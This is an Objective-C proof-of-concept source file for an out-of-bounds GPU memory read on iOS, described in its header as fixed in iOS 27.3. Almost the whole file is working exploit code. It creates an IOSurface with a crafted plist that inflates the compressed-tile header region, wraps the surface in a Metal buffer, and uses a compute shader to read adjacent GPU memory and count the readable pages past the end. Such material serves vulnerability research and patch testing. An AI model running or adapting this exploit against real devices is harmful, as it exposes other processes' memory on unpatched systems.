/*
 * metal_oob_read_poc.m
 *
 * OOB read, fixed in iOS 27.3 (24C69).
 * IOSurface with compressed tiles and an inflated header region gets a
 * GPU VA window much larger than its 64k allocation. Reading past the
 * MTLBuffer length from a compute shader returns adjacent GPU memory.
 * On 24C69 the first read past the length page-faults instead.
 *
 * read only, no kernel write in this version
 *
 * build:
 * clang -arch arm64 -isysroot $(xcrun --sdk iphoneos --show-sdk-path) \
 *   -miphoneos-version-min=17.0 -fobjc-arc \
 *   -framework Metal -framework IOSurface -framework Foundation \
 *   -framework CoreFoundation -O2 -o poc metal_oob_read_poc.m
 */

#import <Foundation/Foundation.h>
#import <Metal/Metal.h>
#import <IOSurface/IOSurfaceRef.h>
#include <stdio.h>
#include <string.h>

#define BUF_SIZE 0x10000

#define LOG(fmt, ...) printf("[poc] " fmt "\n", ##__VA_ARGS__)

static NSString *shaderSrc =
    @"#include <metal_stdlib>\n"
     "using namespace metal;\n"
     "kernel void rd(device uint *buf [[buffer(0)]], "
     "device uint *out [[buffer(1)]], "
     "constant uint &idx [[buffer(2)]]) { out[0] = buf[idx]; }\n";

static uint64_t get_gpu_address(id<MTLBuffer> buf) {
    SEL sel = NSSelectorFromString(@"gpuAddress");
    if (![buf respondsToSelector:sel]) return 0;
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:
        [(NSObject *)buf methodSignatureForSelector:sel]];
    [inv setSelector:sel];
    [inv setTarget:buf];
    [inv invoke];
    uint64_t addr = 0;
    [inv getReturnValue:&addr];
    return addr;
}

/* returns the dword at buf[idx], *faulted set on command buffer error */
static uint32_t gpu_read(id<MTLCommandQueue> q,
                         id<MTLComputePipelineState> pipe,
                         id<MTLBuffer> buf, id<MTLBuffer> out,
                         uint32_t idx, int *faulted) {
    *faulted = 0;
    id<MTLCommandBuffer> cmd = [q commandBuffer];
    id<MTLComputeCommandEncoder> enc = [cmd computeCommandEncoder];
    [enc setComputePipelineState:pipe];
    [enc setBuffer:buf offset:0 atIndex:0];
    [enc setBuffer:out offset:0 atIndex:1];
    [enc setBytes:&idx length:4 atIndex:2];
    [enc dispatchThreadgroups:MTLSizeMake(1,1,1)
        threadsPerThreadgroup:MTLSizeMake(1,1,1)];
    [enc endEncoding];
    [cmd commit];
    [cmd waitUntilCompleted];
    if (cmd.status == MTLCommandBufferStatusError) { *faulted = 1; return 0xDEAD; }
    return ((uint32_t *)[out contents])[0];
}

/* 64x64, 64k alloc, compressed tiles, 1 GiB header region per slice x4 */
static const char *iosurface_xml =
    "<?xml version=\"1.0\" encoding=\"UTF-8\"?>"
    "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
    "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">"
    "<plist version=\"1.0\"><dict>"
    "<key>IOSurfaceWidth</key><integer>64</integer>"
    "<key>IOSurfaceHeight</key><integer>64</integer>"
    "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
    "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
    "<key>IOSurfaceAllocSize</key><integer>65536</integer>"
    "<key>IOSurfaceSliceCount</key><integer>4</integer>"
    "<key>IOSurfacePlaneInfo</key><array><dict>"
    "<key>IOSurfacePlaneWidth</key><integer>64</integer>"
    "<key>IOSurfacePlaneHeight</key><integer>64</integer>"
    "<key>IOSurfacePlaneBytesPerElement</key><integer>4</integer>"
    "<key>IOSurfacePlaneBytesPerRow</key><integer>512</integer>"
    "<key>IOSurfacePlaneSize</key><integer>65536</integer>"
    "<key>IOSurfacePlaneCompressionType</key><integer>4</integer>"
    "<key>IOSurfacePlaneDataRegionBytesPerSlice</key><integer>16384</integer>"
    "<key>IOSurfacePlaneHeaderRegionBytesPerSlice</key><integer>1073741824</integer>"
    "<key>IOSurfacePlaneCompressedTileWidth</key><integer>32</integer>"
    "<key>IOSurfacePlaneCompressedTileHeight</key><integer>32</integer>"
    "<key>IOSurfacePlaneBytesPerCompressedTileHeader</key><integer>8</integer>"
    "<key>IOSurfacePlaneBytesPerTileData</key><integer>4096</integer>"
    "<key>IOSurfacePlaneWidthInCompressedTiles</key><integer>2</integer>"
    "<key>IOSurfacePlaneHeightInCompressedTiles</key><integer>2</integer>"
    "<key>IOSurfacePlaneBytesPerRowOfTileData</key><integer>8192</integer>"
    "<key>IOSurfacePlaneCompressedTileHeaderRegionOffset</key><integer>65536</integer>"
    "<key>IOSurfacePlaneCompressedTileDataRegionOffset</key><integer>0</integer>"
    "<key>IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups</key><integer>0</integer>"
    "</dict></array></dict></plist>";

int main(int argc, char **argv) {
    @autoreleasepool {

    id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
    if (!dev) { LOG("no metal device"); return 1; }
    LOG("gpu: %s", [[dev name] UTF8String]);

    NSError *err = nil;
    id<MTLLibrary> lib = [dev newLibraryWithSource:shaderSrc options:nil error:&err];
    if (!lib) { LOG("shader compile failed: %s", [[err description] UTF8String]); return 1; }
    id<MTLComputePipelineState> rdPipe =
        [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"rd"] error:&err];
    id<MTLCommandQueue> queue = [dev newCommandQueue];
    id<MTLBuffer> outBuf = [dev newBufferWithLength:16 options:MTLResourceStorageModeShared];

    NSData *xmlData = [NSData dataWithBytes:iosurface_xml length:strlen(iosurface_xml)];
    CFPropertyListRef plist = CFPropertyListCreateWithData(
        kCFAllocatorDefault, (__bridge CFDataRef)xmlData,
        kCFPropertyListImmutable, NULL, NULL);
    IOSurfaceRef surf = IOSurfaceCreate((CFDictionaryRef)plist);
    CFRelease(plist);
    if (!surf) { LOG("IOSurfaceCreate failed"); return 1; }

    IOSurfaceLock(surf, 0, NULL);
    void *base = IOSurfaceGetBaseAddress(surf);
    IOSurfaceUnlock(surf, 0, NULL);
    if (!base) { LOG("no base address"); return 1; }
    LOG("surface id=%u alloc=0x%zx", IOSurfaceGetID(surf), IOSurfaceGetAllocSize(surf));

    id<MTLBuffer> f1 = [dev newBufferWithBytesNoCopy:base
                                               length:BUF_SIZE
                                              options:MTLResourceStorageModeShared
                                          deallocator:nil];
    LOG("f1 gpuAddr=0x%llx len=0x%x", get_gpu_address(f1), BUF_SIZE);

    int faulted = 0;
    gpu_read(queue, rdPipe, f1, outBuf, 0, &faulted);
    if (faulted) { LOG("in-bounds read faulted, aborting"); CFRelease(surf); return 1; }

    /* first read past the declared length */
    uint32_t v = gpu_read(queue, rdPipe, f1, outBuf, BUF_SIZE / 4, &faulted);
    if (faulted) {
        LOG("read @ +0x%x : fault, mapping ends at buffer length (fixed build)", BUF_SIZE);
        CFRelease(surf);
        return 0;
    }
    LOG("read @ +0x%x : ok (0x%08x), reads past the buffer work", BUF_SIZE, v);

    /* walk pages until the channel dies, 16k step */
    int pages = 0;
    for (int page = 1; page <= 256; page++) {
        gpu_read(queue, rdPipe, f1, outBuf, page * 0x1000, &faulted);
        if (faulted) break;
        pages++;
    }
    LOG("readable pages past the end: %d (~%d KB window)", pages, pages * 16);

    LOG("vulnerable build, oob read confirmed");
    CFRelease(surf);
    return 0;
    }
}
